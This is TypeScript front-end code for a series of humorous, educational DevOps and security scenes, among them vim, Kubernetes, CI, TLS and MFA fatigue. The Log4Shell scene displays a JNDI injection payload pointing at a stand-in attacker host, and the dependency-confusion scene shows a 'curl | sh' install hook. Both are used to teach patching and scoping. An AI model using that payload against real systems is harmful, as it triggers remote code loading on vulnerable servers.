    const cov = sonar.querySelector<HTMLElement>("[data-sonar-cov]")!;
    const fill = sonar.querySelector<HTMLElement>("[data-sonar-fill]")!;
    const smells = sonar.querySelector<HTMLElement>("[data-sonar-smells]")!;
    const hint = sonar.querySelector<HTMLElement>("[data-sonar-hint]")!;
    const states = [
      { c: 79.9, gate: "FAILED", smells: "1,204", hint: "0.1% away from happiness", next: "Add a test" },
      { c: 80.1, gate: "PASSED", smells: "1,204", hint: "the test asserts true === true", next: "Refactor the legacy module" },
      { c: 62.4, gate: "FAILED", smells: "1,388", hint: "new code counts too", next: "Start over" },
    ];
    let i = 0;
    btn.addEventListener("click", () => {
      i = (i + 1) % states.length;
      const st = states[i];
      cov.textContent = `${st.c}%`;
      fill.style.setProperty("--c", `${st.c}%`);
      status.textContent = `Quality Gate: ${st.gate}`;
      smells.textContent = `code smells: ${st.smells}`;
      hint.textContent = st.hint;
      btn.textContent = st.next;
    });
  }

  /* 49. Snyk: fix the transitive vuln, then install a new one. */
  const snyk = scenesRoot.querySelector<HTMLElement>('[data-scene="snyk"]');
  if (snyk) {
    const btn = snyk.querySelector<HTMLButtonElement>("[data-snyk-btn]")!;
    const status = snyk.querySelector<HTMLElement>("[data-snyk-status]")!;
    const pkg = snyk.querySelector<HTMLElement>("[data-snyk-pkg]")!;
    const note = snyk.querySelector<HTMLElement>("[data-snyk-note]")!;
    const hint = snyk.querySelector<HTMLElement>("[data-snyk-hint]")!;
    const steps = [
      { pkg: "minimist@1.2.0", status: "snyk test: 1 high severity vulnerability", note: "prototype pollution, 3 levels deep", hint: "you never installed minimist", next: "snyk fix" },
      { pkg: "minimist@1.2.8", status: "fix PR opened: minimist 1.2.0 → 1.2.8", note: "tests passed. merged.", hint: "clean. for about a minute.", next: "npm install shiny-new-lib" },
      { pkg: "minimist@1.2.8", status: "snyk test: 3 new vulnerabilities", note: "shiny-new-lib brought 214 friends", hint: "fixed one, installed three", next: "Start over" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(snyk.dataset.step) + 1) % steps.length;
      const st = steps[step];
      snyk.dataset.step = String(step);
      pkg.textContent = st.pkg;
      status.textContent = st.status;
      note.textContent = st.note;
      hint.textContent = st.hint;
      btn.textContent = st.next;
    });
  }

  // Step-through scenes: each click moves to the next step and updates text.
  const stepper = (
    name: string,
    steps: { line?: string; status: string; hint: string; next: string; extra?: (el: HTMLElement) => void }[],
    lineSel?: string,
    onStep?: (el: HTMLElement, step: number) => void,
  ) => {
    const el = scenesRoot.querySelector<HTMLElement>(`[data-scene="${name}"]`);
    if (!el) return;
    const btn = el.querySelector<HTMLButtonElement>(`[data-${name}-btn]`)!;
    const status = el.querySelector<HTMLElement>(`[data-${name}-status]`)!;
    const hint = el.querySelector<HTMLElement>(`[data-${name}-hint]`)!;
    const line = lineSel ? el.querySelector<HTMLElement>(lineSel) : null;
    btn.addEventListener("click", () => {
      const step = (Number(el.dataset.step) + 1) % steps.length;
      const st = steps[step];
      el.dataset.step = String(step);
      status.textContent = st.status;
      hint.textContent = st.hint;
      btn.textContent = st.next;
      if (line && st.line !== undefined) line.textContent = st.line;
      onStep?.(el, step);
    });
  };

  /* 50. Exiting vim. */
  let vimTries = 0;
  stepper(
    "vim",
    [
      { line: "-- INSERT --", status: "vim notes.txt", hint: "just trying to leave", next: "Press Esc" },
      { line: ":q", status: "vim notes.txt", hint: "that should do it", next: "Enter" },
      { line: "E37: No write since last change (add ! to override)", status: "vim: still here", hint: "it wants an exclamation mark", next: "Ctrl+C" },
      { line: "Type  :qa!  and press <Enter> to abandon all changes", status: "vim: helpful, for once", hint: "follow the instructions", next: ":qa! Enter" },
      { line: "[Process exited 0]", status: "vim: exited after 2 years", hint: "tell no one", next: "Open vim again" },
    ],
    "[data-vim-line]",
    (el, step) => {
      if (step > 0) el.querySelector<HTMLElement>("[data-vim-count]")!.textContent = String(++vimTries);
    },
  );

  /* 51. OOM killer: it always chooses the database. */
  const oom = scenesRoot.querySelector<HTMLElement>('[data-scene="oom"]');
  if (oom) {
    const btn = oom.querySelector<HTMLButtonElement>("[data-oom-btn]")!;
    const status = oom.querySelector<HTMLElement>("[data-oom-status]")!;
    const hint = oom.querySelector<HTMLElement>("[data-oom-hint]")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      oom.dataset.phase = "hunting";
      status.textContent = "free -h: 32G of 32G used";
      hint.textContent = "the oom-killer is choosing…";
      later("oom", 1100, () => {
        oom.dataset.phase = "killed";
        status.textContent = "free -h: 24.9G of 32G used";
        hint.textContent = "it chose the database. chrome lives on.";
      });
      later("oom", 4200, () => {
        oom.dataset.phase = "full";
        status.textContent = "free -h: 31.8G of 32G used";
        hint.textContent = "postgres restarted. chrome opened 40 more tabs.";
        btn.disabled = false;
      });
    });
  }

  /* 52. Disk full. */
  stepper(
    "disk",
    [
      { status: "df -h /: 100% used", hint: "the app crashed writing a log", next: "Find the culprit" },
      { status: "du: /var/log/debug.log is 47G", hint: "there it is", next: "truncate -s 0 debug.log" },
      { status: "df -h /: 12% used", hint: "who turned on DEBUG in prod?", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      const u = ["100%", "100%", "12%"][step];
      el.querySelector<HTMLElement>("[data-disk-fill]")!.style.setProperty("--u", u);
      el.querySelector<HTMLElement>("[data-disk-pct]")!.textContent = u;
    },
  );

  /* 53. Zombies: you can't kill what's already dead. */
  stepper("zombie", [
    { status: "ps: 3 processes in state Z", hint: "they are already dead", next: "kill -9 the zombies" },
    { status: "kill -9: nothing happened", hint: "you can't kill what's already dead", next: "kill the parent" },
    { status: "reaped by PID 1. ps is clean.", hint: "fix the parent: handle SIGCHLD", next: "Reset" },
  ]);

  /* 54. sudo make me a sandwich. */
  stepper(
    "sudo",
    [
      { status: "$ make me a sandwich", hint: "ask nicely, as root", next: "sudo make me a sandwich" },
      { status: "$ sudo make me a sandwich", hint: "with great power…", next: "Try it as the intern" },
      { status: "intern is not in the sudoers file", hint: "this incident will be reported. to whom? nobody knows.", next: "Start over" },
    ],
    undefined,
    (el, step) => {
      const cmd = ["$ make me a sandwich", "$ sudo make me a sandwich", "intern$ sudo make me a sandwich"][step];
      const out = ["What? Make it yourself.", "Okay.", "intern is not in the sudoers file. This incident will be reported."][step];
      el.querySelector<HTMLElement>("[data-sudo-cmd]")!.textContent = cmd;
      el.querySelector<HTMLElement>("[data-sudo-out]")!.textContent = out;
    },
  );

  /* 55. systemctl says journalctl, journalctl says systemctl. */
  stepper("journal", [
    { status: "nginx.service: failed", hint: "it will tell you where to look", next: "systemctl status nginx" },
    { status: "see 'journalctl -xe' for details", hint: "fair enough", next: "journalctl -xe" },
    { status: "4,000 lines. see 'systemctl status'.", hint: "you have been here before", next: "systemctl status nginx" },
    { status: "see 'journalctl -xe' for details", hint: "it's a loop. it was always a loop.", next: "nginx -t" },
    { status: 'nginx.conf:42: unexpected ";"', hint: "one semicolon", next: "Fix it and restart" },
    { status: "nginx.service: active (running)", hint: "nginx -t first, next time", next: "Start over" },
  ]);

  /* 56. Cilium: a policy turns the rogue pod's packets into drops. */
  const cilium = scenesRoot.querySelector<HTMLElement>('[data-scene="cilium"]');
  if (cilium) {
    const btn = cilium.querySelector<HTMLButtonElement>("[data-cilium-btn]")!;
    const status = cilium.querySelector<HTMLElement>("[data-cilium-status]")!;
    const hubble = cilium.querySelector<HTMLElement>("[data-cilium-hubble]")!;
    const hint = cilium.querySelector<HTMLElement>("[data-cilium-hint]")!;
    btn.addEventListener("click", () => {
      const on = cilium.dataset.policy !== "on";
      cilium.dataset.policy = on ? "on" : "off";
      status.textContent = on ? "policy: backend → database only" : "policy: allow-all";
      hubble.textContent = on
        ? "hubble: curl-debug → database DROPPED (Policy denied)"
        : "hubble: curl-debug → database FORWARDED";
      hint.textContent = on ? "dropped in the kernel by eBPF. no sidecar needed." : "anyone can talk to the database";
      btn.textContent = on ? "Remove the policy" : "Apply CiliumNetworkPolicy";
    });
  }

  /* 57. Istio: sidecars, mTLS, a traffic split, then the famous 503. */
  stepper("istio", [
    { status: "mesh: off", hint: "plain pod-to-pod traffic", next: "Enable sidecar injection" },
    { status: "mesh: on, mTLS STRICT", hint: "your 3 containers became 6", next: "Apply VirtualService 90/10" },
    { status: "api: v1 90%, v2 10%", hint: "a canary, in YAML", next: "Deploy v2 on Friday" },
    { status: "503 upstream connect error or disconnect/reset before headers", hint: "it's the sidecar. it's always the sidecar.", next: "Fix the DestinationRule" },
    { status: "mesh: healthy again", hint: "the subset name had a typo", next: "Start over" },
  ]);

  /* 58. iptables vs eBPF: 10,000 rules or one map lookup. */
  const ipt = scenesRoot.querySelector<HTMLElement>('[data-scene="iptables"]');
  if (ipt) {
    const btn = ipt.querySelector<HTMLButtonElement>("[data-iptables-btn]")!;
    const status = ipt.querySelector<HTMLElement>("[data-iptables-status]")!;
    const lat = ipt.querySelector<HTMLElement>("[data-iptables-lat]")!;
    const hint = ipt.querySelector<HTMLElement>("[data-iptables-hint]")!;
    btn.addEventListener("click", () => {
      const ebpf = ipt.dataset.mode !== "ebpf";
      ipt.dataset.mode = ebpf ? "ebpf" : "iptables";
      status.textContent = ebpf ? "kube-proxy replacement: eBPF" : "kube-proxy: iptables mode";
      lat.textContent = ebpf ? "0.04 ms" : "3.2 ms";
      hint.textContent = ebpf ? "10,000 rules became one hash lookup" : "every packet reads the rules, top to bottom";
      btn.textContent = ebpf ? "Back to iptables" : "Replace kube-proxy with eBPF";
    });
  }

  // Sets the text of [data-<name>-<key>] inside a scene.
  const put = (el: HTMLElement, name: string, key: string, text: string) => {
    const t = el.querySelector<HTMLElement>(`[data-${name}-${key}]`);
    if (t) t.textContent = text;
  };

  /* 59. RBAC: you are definitely allowed. */
  stepper(
    "rbac",
    [
      { line: "…", status: "kubectl get pods -n prod", hint: "you're definitely allowed", next: "Run it" },
      { line: 'Error: User "dev" cannot list resource "pods" in namespace "prod"', status: "403 Forbidden", hint: "who wrote this RoleBinding?", next: "kubectl auth can-i --list" },
      { line: "you can: get configmaps in default", status: "can-i: almost nothing", hint: "you, last year, as a 'quick test'", next: "Add a RoleBinding" },
      { line: "NAME        READY   STATUS    AGE\napi-7d9     1/1     Running   3d", status: "pods listed. finally.", hint: "least privilege, most tickets", next: "Reset" },
    ],
    "[data-rbac-out]",
    (el, step) => put(el, "rbac", "code", step === 3 ? "200" : "403"),
  );

  /* 60. PVC stuck in Pending. */
  stepper(
    "pvc",
    [
      { status: "pvc/data: Pending", hint: "waiting for a volume. forever.", next: "kubectl describe pvc data" },
      { status: 'storageclass "fast-ssd" not found', hint: "it was called gp3 all along", next: "Fix storageClassName" },
      { status: "pvc/data: Bound", hint: "the pod is finally scheduled", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "pvc", "state", ["Pending", "Pending", "Bound"][step]);
      put(el, "pvc", "pv", ["???", "no class", "pv-8c2"][step]);
    },
  );

  /* 61. ImagePullBackOff from a tag typo. */
  stepper(
    "pull",
    [
      { status: "web-5c9: ImagePullBackOff", hint: "the image is definitely there", next: "Check the tag" },
      { status: "registry has: 1.4.2", hint: "you typed 1.42", next: "Fix the tag" },
      { status: "web-5c9: Running", hint: "one dot. 40 minutes.", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "pull", "tag", step === 2 ? "1.4.2" : "1.42");
      put(el, "pull", "err", ["manifest unknown", "1.42 ≠ 1.4.2", "pulled in 3s"][step]);
    },
  );

  /* 62. Node NotReady. */
  stepper(
    "notready",
    [
      { status: "node-2: NotReady", hint: "pods will be evicted in 5 minutes", next: "Check the kubelet" },
      { status: "kubelet: disk pressure. pods evicted.", hint: "node-3 took everyone in", next: "Clean the disk and restart kubelet" },
      { status: "node-2: Ready", hint: "pods never move back. that's fine.", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "notready", "label", step === 2 ? "Ready" : "NotReady"),
  );

  /* 63. CPU limits throttling. */
  stepper(
    "throttle",
    [
      { status: "p99 latency: 1.8 s", hint: "set in 2021 by someone who left", next: "Remove the CPU limit" },
      { status: "p99 latency: 90 ms", hint: "the CPU was idle. the limit wasn't.", next: "Put the limit back" },
    ],
    undefined,
    (el, step) => {
      put(el, "throttle", "pct", step ? "throttled: 0%" : "throttled: 64%");
      put(el, "throttle", "limit", step ? "limit: none" : "limit: 500m");
    },
  );

  /* 64. etcd backup. */
  stepper("etcd", [
    { status: "last etcd snapshot: never", hint: "the cluster's memory, unbacked", next: "etcdctl snapshot save" },
    { status: "Snapshot saved at snapshot.db", hint: "a backup you never restore is a hope", next: "Run a restore drill" },
    { status: "restore drill: passed in 4m", hint: "now put it in a cron job", next: "Reset" },
  ]);

  /* 65. cert-manager renewal. */
  stepper(
    "certm",
    [
      { status: "certificate web-tls: expires in 14 days", hint: "renewal keeps failing, quietly", next: "kubectl describe certificate" },
      { status: "challenge pending: 404 on /.well-known/", hint: "the ingress eats the ACME path", next: "Fix the ingress class" },
      { status: "web-tls: Ready, renewed for 90 days", hint: "see you in 60 days", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "certm", "days", step === 2 ? "90 days left" : step === 1 ? "13 days left" : "14 days left");
      put(el, "certm", "acme", step === 2 ? "HTTP-01 challenge: valid" : "HTTP-01 challenge: 404");
    },
  );

  /* 66. kubectl delete in the wrong context. */
  stepper(
    "ctx",
    [
      { line: "thought this was staging", status: "context: prod-eu", hint: "cleaning up staging. probably.", next: "Press Enter" },
      { line: 'deployment.apps "payments" deleted', status: "context: prod-eu", hint: "that was fast", next: "Look at the prompt" },
      { line: "…the context badge was right there", status: "CONTEXT: PROD-EU", hint: "the phone is ringing", next: "Re-sync from Argo CD" },
      { line: "argocd: payments Synced, Healthy", status: "payments restored from git", hint: "GitOps: the undo button for humans", next: "Reset" },
    ],
    "[data-ctx-out]",
  );

  /* 67. docker system prune. */
  stepper("prune", [
    { status: "disk: 98% used", hint: "all those dangling images", next: "docker system prune -a" },
    { status: "disk: 31% used", hint: "47 GB of 'might need it later'", next: "docker compose up" },
    { status: "pulling 4.2 GB of images…", hint: "you did need it later", next: "Reset" },
  ]);

  /* 68. Layer cache busted by COPY . . */
  stepper(
    "cache",
    [
      { status: "docker build: 6m 12s", hint: "you only edited the README", next: "Copy package.json first" },
      { status: "docker build: 9s", hint: "dependencies cached, code copied last", next: "Undo" },
    ],
    undefined,
    (el, step) => put(el, "cache", "npm", step ? "CACHED" : "5m 58s"),
  );

  /* 69. :latest roulette. */
  stepper(
    "latest",
    [
      { status: "web:latest is running", hint: "same tag, different code", next: "Pin the tag" },
      { status: "web:1.9.0 everywhere", hint: "boring. predictable. good.", next: "Go back to :latest" },
    ],
    undefined,
    (el, step) => {
      el.querySelectorAll<HTMLElement>("[data-latest-ver]").forEach((v, i) => {
        v.textContent = step ? "v1.9.0" : i ? "v1.9.0" : "v1.4.2";
      });
      el.querySelectorAll<HTMLElement>(".reel > span").forEach((t) => (t.textContent = step ? "web:1.9.0" : "web:latest"));
    },
  );

  /* 70. Port is already allocated. */
  stepper(
    "port",
    [
      { status: "docker run -p 8080:80 web", hint: "who is on 8080?", next: "lsof -i :8080" },
      { status: "old-web, up 3 weeks", hint: "your test from last month", next: "docker rm -f old-web" },
      { status: "web: up on :8080", hint: "until next month's test", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "port", "state", step === 2 ? "running" : "failed");
      put(el, "port", "err", ["port is already allocated", "found it", "listening"][step]);
    },
  );

  /* 71. Container exits immediately. */
  stepper(
    "exits",
    [
      { line: 'CMD ["nginx"]', status: "web: Exited (0) 1 second ago", hint: "it started. then it didn't.", next: "docker logs web" },
      { line: 'CMD ["nginx"]   # forks to background', status: "logs: (empty)", hint: "PID 1 finished, so the container did", next: "Run it in the foreground" },
      { line: 'CMD ["nginx", "-g", "daemon off;"]', status: "web: Up 2 minutes", hint: "containers need a foreground process", next: "Reset" },
    ],
    "[data-exits-cmd]",
  );

  /* 72. Terraform state lock. */
  stepper(
    "tflock",
    [
      { status: "Error acquiring the state lock", hint: "dave has the lock. dave is on a beach.", next: "terraform force-unlock" },
      { status: "Are you sure? Only 'yes' will be accepted", hint: "what if dave is mid-apply?", next: "yes" },
      { status: "Terraform state has been unlocked", hint: "dave's plan never ran. it's fine.", next: "Reset" },
    ],
    undefined,
    (el, step) =>
      put(el, "tflock", "info", step === 2 ? "Lock released." : step === 1 ? "ID: 9f3c… (dave@laptop)" : "Who: dave@laptop. Created: 3 days ago."),
  );

  /* 73. A public S3 bucket. */
  stepper("s3", [
    { status: "s3://acme-backups: public", hint: "it was just for a demo", next: "Check who's reading" },
    { status: "GET requests today: 41,000", hint: "the internet found your backups", next: "Block Public Access" },
    { status: "Block Public Access: on", hint: "now rotate everything that was in there", next: "Reset" },
  ]);

  /* 74. Spot interruption. */
  stepper("spot", [
    { status: "spot instance: 70% cheaper", hint: "what could go wrong", next: "Wait" },
    { status: "interruption notice: 2 minutes", hint: "AWS wants it back", next: "Drain the node" },
    { status: "pods moved to on-demand", hint: "cheap, as long as you plan to lose it", next: "Reset" },
  ]);

  /* 75. Route 53 TTL. */
  stepper("ttl", [
    { status: "changed api → 10.0.2.9", hint: "should be instant, right?", next: "Check from home" },
    { status: "dig from home: still 10.0.1.5", hint: "the TTL was 86400. that's a day.", next: "Wait 24 hours" },
    { status: "dig: 10.0.2.9 (mostly)", hint: "one ISP ignores TTLs. lower it before you migrate.", next: "Reset" },
  ]);

  /* 76. The CloudWatch Logs bill. */
  stepper(
    "cwlogs",
    [
      { status: "log level: DEBUG", hint: "just for troubleshooting. temporarily.", next: "Open the bill" },
      { status: "ingestion: 9.6 TB this month", hint: "$0.50 per GB, every health check", next: "INFO level, 14-day retention" },
      { status: "log level: INFO", hint: "'temporarily' was 8 months", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "cwlogs", "cost", ["$38", "$4,812", "$212"][step]),
  );

  /* 77. Auto scaling, a little late. */
  stepper("asg", [
    { status: "instances: 2. traffic: normal", hint: "the launch is at 9:00", next: "9:00, launch!" },
    { status: "traffic ×20. instances: 2. CPU 100%", hint: "the alarm waits 5 min, boot takes 4", next: "Wait for the new instances" },
    { status: "instances: 12. traffic: normal", hint: "they arrived for the after-party", next: "Schedule it next time" },
    { status: "scheduled scale-out at 8:45", hint: "warm before the rush", next: "Reset" },
  ]);

  /* 78. Jenkins plugin updates. */
  stepper(
    "jenkins",
    [
      { status: "Jenkins: 47 plugin updates", hint: "how bad can it be", next: "Update all" },
      { status: "5 plugins failed to load", hint: "requires workflow-api 2.x", next: "Restart Jenkins" },
      { status: "Jenkins: offline", hint: "this is why it was on 2.204", next: "Restore from backup" },
      { status: "Jenkins: back. 47 plugin updates.", hint: "the circle of life", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "jenkins", "count", ["47 updates", "5 failed", "offline", "47 updates"][step]),
  );

  /* 79. A green pipeline and a broken site. */
  stepper(
    "green",
    [
      { line: "./deploy.sh || true", status: "pipeline: passed", hint: "ship it", next: "Open the site" },
      { line: "./deploy.sh || true", status: "app.acme.com: 500", hint: "every check was green", next: "Read the deploy step" },
      { line: "./deploy.sh || true", status: "deploy.sh exited 1. nobody heard.", hint: "someone silenced it in 2022", next: "Remove || true" },
      { line: "./deploy.sh", status: "pipeline: failed (correctly)", hint: "the bad build never went live", next: "Reset" },
    ],
    "[data-green-line]",
    (el, step) => {
      put(el, "green", "code", ["—", "500", "500", "200"][step]);
      put(el, "green", "mark", step === 3 ? "✗" : "✓");
    },
  );

  /* 80. The merge queue. */
  stepper("mergeq", [
    { status: "merge queue: 1 of 7", hint: "your PR is first. a typo fix.", next: "Merge" },
    { status: "#482 failed in the queue", hint: "a flaky test, right behind you", next: "Re-queue" },
    { status: "merge queue: 7 of 7", hint: "you're last now", next: "Wait" },
    { status: "merged after 3 hours", hint: "for one character", next: "Reset" },
  ]);

  /* 81. A CI cache miss. */
  stepper(
    "cimiss",
    [
      { status: "CI: 2 min with cache", hint: "the cache keeps it quick", next: "Bump one dependency" },
      { status: "cache miss: the key changed", hint: "the key is a hash of the lockfile", next: "Run CI" },
      { status: "CI: 14 min, downloading the internet", hint: "every runner, every branch", next: "Add restore-keys" },
      { status: "partial hit: 3 min", hint: "restore-keys: npm-linux-", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "cimiss", "key", ["npm-linux-9f2c1a", "npm-linux-4be07d", "npm-linux-4be07d", "npm-linux-* (fallback)"][step]);
      put(el, "cimiss", "hit", ["HIT", "MISS", "MISS", "PARTIAL HIT"][step]);
      put(el, "cimiss", "time", ["2m 04s", "…", "14m 31s", "3m 12s"][step]);
    },
  );

  /* 82. The error budget. */
  stepper(
    "budget",
    [
      { status: "error budget: 100% left", hint: "99.9% leaves 43 minutes a month", next: "Ship the big refactor" },
      { status: "error budget: 12% left", hint: "38 minutes of 500s", next: "Ship one more feature" },
      { status: "error budget: spent", hint: "reliability work only, until January", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "budget", "left", ["43m 49s left", "5m 15s left", "0s left"][step]),
  );

  /* 83. Alert fatigue. */
  stepper(
    "fatigue",
    [
      { status: "alerts today: 0", hint: "a quiet on-call", next: "Turn on every alert" },
      { status: "alerts today: 1,284", hint: "disk 81%, disk 82%, disk 81%…", next: "Find the real one" },
      { status: "the outage was alert #947", hint: "nobody read past #200", next: "Alert on symptoms" },
      { status: "alerts today: 3. all real.", hint: "page a human only when a human must act", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "fatigue", "count", ["0", "1,284", "1,284", "3"][step]),
  );

  /* 84. Counting nines. */
  stepper(
    "nines",
    [
      { status: "SLO: 99%", hint: "how hard can one more nine be?", next: "Add a nine" },
      { status: "SLO: 99.9%", hint: "a long lunch, once a month", next: "Add a nine" },
      { status: "SLO: 99.99%", hint: "one slow deploy a year", next: "Add a nine" },
      { status: "SLO: 99.999%", hint: "the length of a single page-out", next: "Check your dependencies" },
      { status: "your cloud's SLA: 99.9%", hint: "you can't beat what you run on", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "nines", "num", ["99%", "99.9%", "99.99%", "99.999%", "99.9%"][step]);
      put(el, "nines", "down", ["3.65 days", "8.77 hours", "52.6 minutes", "5.26 minutes", "8.77 hours"][step]);
    },
  );

  /* 85. A blameless postmortem. */
  stepper(
    "postmortem",
    [
      { line: "…", status: "postmortem: draft", hint: "keep it blameless", next: "Write the root cause" },
      { line: "Dave.", status: "postmortem: draft", hint: "that is not blameless", next: "Try again" },
      { line: "a human error by D—", status: "postmortem: draft", hint: "closer. still no.", next: "Try again" },
      { line: "the deploy had no review and no rollback", status: "postmortem: published", hint: "fix the system, not Dave", next: "Reset" },
    ],
    "[data-postmortem-line]",
    (el, step) => put(el, "postmortem", "stamp", step === 3 ? "PUBLISHED" : "NOT BLAMELESS"),
  );

  /* 86. The runbook. */
  stepper(
    "runbook",
    [
      { line: "1. ask Dave", status: "incident: payments down", hint: "luckily there's a runbook", next: "Open RUNBOOK.md" },
      { line: "1. ask Dave", status: "RUNBOOK.md, step 1: ask Dave", hint: "that's the whole runbook", next: "Message Dave" },
      { line: "1. ask Dave", status: "Dave left the company in 2023", hint: "the bus factor was 1", next: "Write the real runbook" },
      { line: "1. check /healthz\n2. roll back in Argo CD\n…12 steps, tested", status: "payments: recovered", hint: "now anyone can fix it at 3 AM", next: "Reset" },
    ],
    "[data-runbook-steps]",
    (el, step) => {
      put(el, "runbook", "dave", ["Dave", "Dave", "left in 2023", "Dave (thanks)"][step]);
      put(el, "runbook", "edited", step === 3 ? "last edited: today" : "last edited: 2021");
    },
  );

  /* 87. The TLS certificate countdown. */
  stepper(
    "tlscd",
    [
      { status: "api.acme.com cert: 30 days left", hint: "there's a calendar reminder", next: "Snooze the reminder" },
      { status: "cert: 2 days left", hint: "snoozed 28 times", next: "It's Saturday now" },
      { status: "NET::ERR_CERT_DATE_INVALID", hint: "every customer, at once", next: "Renew it and automate it" },
      { status: "cert: renews itself every 60 days", hint: "a cron and an ACME client. never again.", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "tlscd", "days", ["30", "2", "0", "90"][step]);
      put(el, "tlscd", "bar", step === 2 ? "⚠︎ Not secure" : "🔒︎ api.acme.com");
      put(el, "tlscd", "body", step === 2 ? "Your connection is not private" : "Welcome back");
    },
  );

  /* 88. Log4Shell. */
  stepper(
    "log4j",
    [
      { line: "username: alice", status: "logger: log4j 2.14", hint: "logging a username. harmless.", next: "Try another username" },
      { line: "username: ${jndi:ldap://evil.example/x}", status: "log4j: looking it up…", hint: "the logger fetched code from the internet", next: "Find every log4j" },
      { line: "username: ${jndi:ldap://evil.example/x}", status: "log4j found in 214 jars", hint: "including the vendor's appliance", next: "Patch to 2.17.1" },
      { line: "username: ${jndi:ldap://evil.example/x}", status: "patched: 214 of 214", hint: "it was a Friday in December", next: "Reset" },
    ],
    "[data-log4j-line]",
    (el, step) => {
      put(el, "log4j", "ver", step === 3 ? "log4j 2.17.1" : "log4j 2.14");
      put(el, "log4j", "jars", step === 3 ? "214 of 214 patched" : "log4j in 214 jars");
    },
  );

  /* 89. MFA fatigue. */
  stepper(
    "mfa",
    [
      { status: "MFA: push notifications", hint: "secure by default", next: "3 AM: one push" },
      { status: "Approve sign-in? ×47", hint: "someone has the password", next: "Approve, to make it stop" },
      { status: "approved. the attacker is in.", hint: "that's MFA fatigue", next: "Use number matching" },
      { status: "enter the number shown: 42", hint: "and hardware keys for admins", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "mfa", "screen", ["🔒︎", "47 requests", "Approved", "42"][step]),
  );

  /* 90. Dependency confusion. */
  stepper(
    "depconf",
    [
      { status: "npm install acme-utils", hint: "our own internal package", next: "Run install" },
      { status: "installed acme-utils@99.0.0", hint: "from public npm. who published that?", next: "Read its postinstall" },
      { status: "postinstall: curl | sh", hint: "the higher version wins", next: "Scope it: @acme/utils" },
      { status: "installed @acme/utils@1.2.0", hint: "scoped, pinned, private registry only", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "depconf", "pick", ["?", "→", "→", "←"][step]);
      put(el, "depconf", "int", step === 3 ? "@acme/utils 1.2.0" : "acme-utils 1.2.0");
    },
  );

  /* 91. chmod 777. */
  stepper(
    "chmod",
    [
      { status: "Permission denied", hint: "the app can't read its config", next: "chmod 777" },
      { status: "it works!", hint: "everyone can read it now", next: "Who is everyone?" },
      { status: "everyone. the DB password is in there.", hint: "and anyone can edit it", next: "chown app; chmod 640" },
      { status: "-rw-r----- app config.yml", hint: "least privilege, not most", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "chmod", "perm", ["-rw-------", "-rwxrwxrwx", "-rwxrwxrwx", "-rw-r-----"][step]);
      put(el, "chmod", "owner", step === 3 ? "app config.yml" : "root config.yml");
    },
  );

  /* 92. SSH host key changed. */
  stepper(
    "hostkey",
    [
      { status: "ssh prod-db-1", hint: "same server as always", next: "Connect" },
      { status: "host key changed", hint: "someone could be eavesdropping", next: "Delete it from known_hosts" },
      { status: "connected", hint: "did anyone check why? no one checks why.", next: "Check why" },
      { status: "fingerprint verified", hint: "this time, it was fine", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "hostkey", "out", [
        "connecting…",
        "@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@",
        "Warning: Permanently added 'prod-db-1' to known hosts.",
        "terraform rebuilt prod-db-1 last night. new key is in the change log.",
      ][step]);
      const fp = ["9fK2…", "Q2xw…"];
      put(el, "hostkey", "old", `known: SHA256:${step >= 2 ? fp[1] : fp[0]}`);
      put(el, "hostkey", "new", `server: SHA256:${step >= 1 ? fp[1] : fp[0]}`);
      put(el, "hostkey", "eq", step === 1 ? "≠" : "=");
    },
  );

  /* 93. cron runs in UTC. */
  stepper(
    "cronutc",
    [
      { status: "0 2 * * *  backup.sh", hint: "runs at 2 AM, nice and quiet", next: "Check when it ran" },
      { status: "it ran at 7:30 AM", hint: "the server lives in UTC", next: "Look at the database" },
      { status: "backup during the morning peak", hint: "the database is not amused", next: "Set CRON_TZ" },
      { status: "CRON_TZ=Asia/Colombo", hint: "or learn to think in UTC", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "cronutc", "server", step === 3 ? "20:30" : "02:00");
      put(el, "cronutc", "local", ["02:00?", "07:30", "07:30", "02:00"][step]);
      put(el, "cronutc", "line", step === 3 ? "CRON_TZ=Asia/Colombo  0 2 * * *  /opt/backup.sh" : "0 2 * * *  /opt/backup.sh");
    },
  );

  /* 94. It pings, so it's fine. */
  stepper(
    "icmp",
    [
      { status: "app is down", hint: "is the server even up?", next: "ping 10.0.2.9" },
      { status: "64 bytes from 10.0.2.9: 0.4 ms", hint: "it pings! so it's the app.", next: "curl 10.0.2.9:8080" },
      { status: "curl: connection timed out", hint: "ping is ICMP. your app is TCP.", next: "Open 8080 in the security group" },
      { status: "curl: 200 OK", hint: "a ping proves almost nothing", next: "Reset" },
    ],
    undefined,
    (el, step) => put(el, "icmp", "tcp", step === 3 ? "✓" : "✗"),
  );

  /* 95. tail -f on a rotated log. */
  stepper(
    "tailf",
    [
      { status: "tail -f app.log", hint: "waiting for the error to happen", next: "Wait" },
      { status: "47 minutes of tail -f", hint: "nothing. not one line.", next: "ls /var/log/app" },
      { status: "app.log was rotated at midnight", hint: "tail -f still follows the old file", next: "tail -F app.log" },
      { status: "following the new app.log", hint: "capital F follows the name", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "tailf", "old", step >= 2 ? "app.log.1" : "app.log");
      put(el, "tailf", "cmd", step === 3 ? "$ tail -F app.log" : "$ tail -f app.log");
      put(el, "tailf", "out", step === 3 ? "ERROR payment timeout ← there" : "INFO started");
    },
  );

